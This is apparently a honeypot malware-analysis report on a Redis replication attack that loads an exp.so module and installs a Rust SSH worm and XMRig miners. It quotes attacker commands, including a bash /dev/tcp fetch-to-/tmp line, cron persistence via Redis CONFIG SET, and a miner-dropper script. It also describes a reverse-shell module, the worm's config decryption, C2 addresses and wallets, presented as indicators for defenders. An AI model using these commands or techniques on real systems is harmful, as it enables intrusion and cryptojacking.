# 23 — Redis: SLAVEOF → `exp.so` module → cron → Rust worm + XMRig

Captured on 2026-12-09 (17:00–19:13 UTC) by the Redis and SSH sensor. The binaries are not in the repo.

## Attack chain (Redis)
1. The client `43.135.1[.]48` sends `SLAVEOF <C2> <port>`: the honeypot becomes a replica and receives a file via the `PSYNC` protocol (`redis-psync://`).
2. The file is `exp.so`, a Redis module; the `system.exec` command that appears right after in the logs implies it was loaded (`MODULE LOAD`, not visible in the logs).
3. `system.exec bash -c "exec 6<>/dev/tcp/<C2>/<port> && echo -n 'GET /linux' >&6 && cat 0<&6 > /tmp/<name>"`: downloads the `linux` binary without curl or wget, using only bash.
4. In parallel it tries persistence: `set x "\n* * * * * <same line>"` with `CONFIG SET dir` pointing to the cron folder. Every minute the line checks with `ps | grep` that the process (random 10-character name) is alive, otherwise it downloads and runs it again. It passes a long argument to the executable (encrypted configuration, decrypted below).
5. The attacker is `43.135.1[.]48` (408 events in the log). Other Redis clients (`54.86.87[.]30`, `36.137.113[.]226`) are scanners without a sample.

## Samples (25, 25 distinct hashes)
| File | SHA-256 | What it is |
|---|---|---|
| `976e3772…_redis_linux` | 976e3772ffea7499f7c119e956a5a71806f8f054caf174978fa888b254dd22a0 | Static x86-64 ELF, UPX, 1.4 MB. Rust worm (see below) |
| `f12feb87…_redis_exp.so` | f12feb8785adcc2413a38e270a6867093d0fb62e08f5538f8a66d22ce60b2bd5 | Redis module with `system.exec` and `system.rev` |
| `b0e1ae6d…_ssh_xmrig-x64` | b0e1ae6d73d656b203514f498b59cbcf29f067edf6fbd3803a3de7d21960848d | XMRig 8.3 MB (musl, Alpine, GCC 13) |
| `ceb40ebe…_ssh_.c5635.json` | ceb40ebe5c57149d4351f932632d98b02f00cb1cf168c01ef3c3687014dbde8c | XMRig config: pool `gulf.moneroocean[.]stream:10128`, `rig-id` n87, name `sysd`; wallet absent from the file |
| `f6061899…_ssh_payload.bin` | f60618995532cab5ae6385cc30f49e548a221360de03d03681995ccb5307700f | Not malware: HTML of the 1.1.1.1 home page, downloaded as a connectivity check |
| 20 × `*_redis_x.sh` | `SHA256_samples.txt` | Cron line, ~530 bytes, all different |

### Distribution servers (in the 20 crons)
| C2 (port) | Crons |
|---|---|
| `8.218.74[.]162:60123` | 6 |
| `47.242.120[.]223:60125` | 4 |
| `47.242.16[.]134:60147` | 3 |
| `8.218.26[.]127:60127` | 3 |
| `203.57.109[.]214:60114` | 3 |
| `47.83.139[.]186:60128` | 1 |

The ports are of the 601xx type: one instance per host. Not contacted.

## `exp.so` (decompiled: `decompiled/redis_exp_so_f12feb87.c`)
- Standard "RedisModules-ExecuteCommand" module.
- `DoCommand`: `popen(argument, "r")` and returns the output to the Redis client.
- `RevShellCommand`: `socket` + `connect` + `dup2` + `execve` (reverse shell).

## `redis_linux` (UPX → Rust)
- Packed with UPX using the 64-bit stub. Unpacked by emulating the stub with Unicorn (`script/unupx_x86_64_emulazione.py`); OEP `0x72698c`; the reconstructed image is in `redis_linux_unpacked.elf` (not in the repo) (SHA-256 `5a243ca00d2d4f0006c1d7d4df17fd091389c7ffde870211d86d727ba0bcfb0d`; not a capture, reconstructed header).
- Language: Rust (tokio 1.28, `makiko` 0.2.2 for the SSH client, `ed25519-dalek`, `regex`, `etherparse`). Source paths: `src/app/{land,update,get_pub_addr}.rs`, `src/exp/{redis,ssh,sshkey_exp,handler,exp_baseinfo}.rs`, `src/transport/{tcp,rrstream}.rs`, `src/common/{enc,http}.rs`.
- Functions inferred from the strings (not from full decompilation, which was not done on 6 MB of Rust without symbols):
  - **Spreading:** SSH brute force with an embedded list of common passwords (`123456`, `admin`, `root123`, `P@55w0rd!`, `ubuntu@123` …); reading `~/.ssh/config`, `known_hosts` and `.bash_history` to find other hosts; `scp` and `-i` to copy itself; `redis` module with `system.exec "bash -c …"`.
  - **Password change:** `echo "" | chpasswd` / `sudo -S chpasswd` (the password is in the configuration, not in clear text).
  - **Other:** `chmod 777 /tmp/`, `nohup bash -c "…"`, `GET /ip` to learn the public IP, self-update (`app/update.rs`).
  - **Configuration:** encrypted (`common/enc.rs`); keys: `main_servers`, `exp_servers`, `reliable_nodes`, `self_conf`, `user_pass`, `moniotr_pass`. The long argument of the crons is this configuration (decrypted below).

## Decrypted configuration (`src/common/enc.rs`)
Format: `data = ciphertext || key (L bytes) || 2 bytes`, with `L = data[-2] XOR data[-1]` (9..30) and `out[i] = in[i] ^ k[i % L] ^ k[L-1-i % L]`. The cron argument is this block in base64. Decompiled functions in `decompiled/worm_rust_enc_rs_functions.c` (decryption `FUN_004cb4f6`, encryption `FUN_004ddc88`); tool `script/decrypt_config_worm.py`.

All 20 crons contain the same list of nodes, preceded by a letter: `A` in 16 crons, `M` in 4 (meaning not determined):

```
A 47.242.16[.]134:60147 47.83.139[.]186:60128 8.218.74[.]162:60123 8.218.26[.]127:60127 47.242.120[.]223:60125 203.57.109[.]214:60114 43.135.1[.]48:60122 8.218.171[.]146:60130 8.217.47[.]248:60109 47.242.113[.]239:60109
```

- 10 distinct nodes, not 6: besides the 6 C2s of the crons there are `43.135.1[.]48:60122` (also the Redis attacker), `8.218.171[.]146:60130`, `8.217.47[.]248:60109` and `47.242.113[.]239:60109`. `47.242.16[.]134:60147` appears twice.
- The worm receives from the argument the list of servers to connect to; the network is multi-node on 601xx ports.
- The network logic was not decompiled: the role of each node (`main_servers`, `exp_servers`, `reliable_nodes`) is not determined.


## SSH chain (same day, different origin)
- `23.150.4[.]29` runs `scp` of XMRig to `/usr/lib/.cache/.sysd` and of the config to `/usr/lib/.cache/.sysd.json` (process name `sysd`, `huge-pages` enabled, `donate-level` 1).
- `46.29.166[.]88` runs a connectivity check towards 1.1.1.1.

- On 2026-12-09 20:16 UTC `79.112.109[.]134` delivered via `scp` a second XMRig config, `kworker` (`~/.cache/kworker.json`, SHA-256 `a295cf73ccbdd6aa7f437350cbd0b89cb37ae2c05722e035d46571445c9b95ab`), with the same pool and `rig-id` `n87`: probably the same actor.

## Detection
YARA rules in `../yara/redis_cron_rust_worm.yar`; IOCs in `ioc_feeds/`.

## Update 2026-12-10
Another `kworker` config from `79.112.109[.]134` (SHA-256 `3e93db894279b171742edcf5b3f0580be77209ca925b365eb908ecabbf543661`): same pool and `rig-id` `n87`, wallet in clear text `43Hwpn4QfEa82caFUWcTNSGD5XNNR58m4XJ5M2BE4oVvFJFEXwWsfv8Ky76EcRxLEGc99CA254Hjy8kVvPBnHhb7JHbzqdD`.

## Update 2026-12-15: new `redis_linux` build (8.6 MB) and "miner only" variant

### Cron `x` with `/dev/tcp` download (2026-12-13 19:18 UTC, `43.167.209[.]26`)
The Redis command `SET x` writes into cron a line that, if the process `prdcgspZYf` does not exist, opens `/dev/tcp/43.167.209[.]26/9091`, sends `GET /linux` and saves the response to `/tmp/prdcgspZYf`; then it makes it executable and starts it with a long argument (base64 of undecrypted binary data). The downloaded binary is `redis_linux`; the sensor received it twice (19:18:21 and 19:18:37).

| File | SHA-256 | Size |
|---|---|---|
| `8f88c7bbcd2a3041_redis_x.sh` | `8f88c7bbcd2a30414b4ce0ca84e1c1eb0fcf0ff514087662034df825572bc795` | 999 B |
| `a505de0af54408dc_redis_linux` | `a505de0af54408dcde2f869608398a409908543a43fad15397a342b2200f8a52` | 3716336 B |

### `redis_linux` `a505de0a…`
- Static x86-64 ELF, packed with **UPX using the NRV2E method** and the `UPX!` signature replaced with `0000` (which is why `upx -d` and standard detectors do not see it). Unpacked with `upx_nrv2e.py` (the script is in this folder): **8587460 bytes**, SHA-256 `e68e698d0dbe2482a8cd7664694cf80fd79c49f84f2d347640c65df82e17e0a3`. The old `976e3772…` weighed 1.4 MB: this build is much larger.
- Written in Rust. From the strings: SSH client (reads `~/.ssh/config`, `known_hosts`, `.bash_history`, uses `scp`), embedded OpenSSL, SQLite, Ed25519 signing, netlink `sock_diag` queries, `TracerPid`/`ptrace` check and core dump disabling, command `nohup bash -c "/tmp/chmod 777 …"`, use of `/tmp/lua` and the message `start/finish fast: redis:env(`.
- Same infection scheme and same file name as the build described above: the family is the same. **Not decompiled**: the analysis is based on the strings, and the argument passed by the cron is not decrypted.

### Miner-only `x.sh` (2026-12-15 12:29 UTC, `93.152.220[.]44:8123`)
`sh` script of 781 bytes, downloaded from Redis with `hxxp://93.152.220[.]44:8123/x.sh`:
1. downloads `xmrig` from `hxxp://93.152.220[.]44:8123/xmrig` to `/tmp` (if missing);
2. starts it with `nohup` towards the pool `103.7.55[.]233:443` (TLS), `--randomx-mode=light`, a single thread, `--donate-level=0`, worker name `xc_<hostname>`;
3. sends telemetry `GET` requests to the same server with the hostname and status (`r1-<host>`, `r2-<host>-<binary bytes>`, `r3-<host>-<processes>-<start of the log>`).

Monero wallet: `44mM7DHmom1GZNPgg2dXyzB73G48CndigKP8wN4RwGGE2fWorCuHdjUYbvQptAMPqgXsvsQ5fcf1fgcNEAaXJpzJUB2eez8`.

| File | SHA-256 | Size |
|---|---|---|
| `40ced4e48305b798_redis_x.sh` | `40ced4e48305b798a55a5eb440f2308713f665828032dfd33ac7b7e1cbd4164f` | 781 B |

At the same time the sensor received `redis_payload.bin`: 3 bytes, text `ok`, a probe without payload (not archived).

## Update 2026-12-28: second `exp.so` build, not stripped

| File | Size | SHA-256 |
|---|---:|---|
| `cf4c6ac09be22511_redis_exp.so` | 44320 B | `cf4c6ac09be225112faaef95316a137eff30e91c0f5f8e7aaf0a4bcc6c76f477` |

Same function as `f12feb87…` (Redis module with `system.exec` and `system.rev`, the latter with `RevShellCommand` and `execve("/bin/sh")`) but 44,320 B, **not stripped** and with the build path of a CTF (`RedisModulesSDK/example`): it is the public "Redis master/slave RCE" exploit compiled by the attacker. No embedded address. Decompiled in `decompiled/redis_exp_so_cf4c6ac0.c` (35 functions).

IOC: Redis commands `system.exec`, `system.rev`; string `RevShellCommand`.
